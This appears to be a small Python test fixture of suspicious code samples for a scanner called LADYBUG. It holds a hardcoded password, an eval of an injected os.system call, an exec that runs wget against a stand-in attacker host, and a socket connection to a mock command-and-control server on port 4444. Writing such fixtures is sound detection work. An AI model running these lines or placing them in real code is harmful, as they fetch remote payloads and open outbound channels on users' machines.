# sample_suspicious.py — DO NOT RUN (for testing LADYBUG only)

import subprocess
import base64

# Hardcoded credential (bad practice)
password = "superSecret123"

# Decoding a hidden payload
payload = base64.b64decode("aGVsbG8gd29ybGQ=")

# Dynamic evaluation
user_input = "__import__('os').system('whoami')"
eval(user_input)

# Download something from the internet
exec("import os; os.system('wget http://evil.example.com/payload.sh')")

# Command and control communication attempt
import socket
s = socket.socket()
s.connect(("malicious-server.com", 4444))
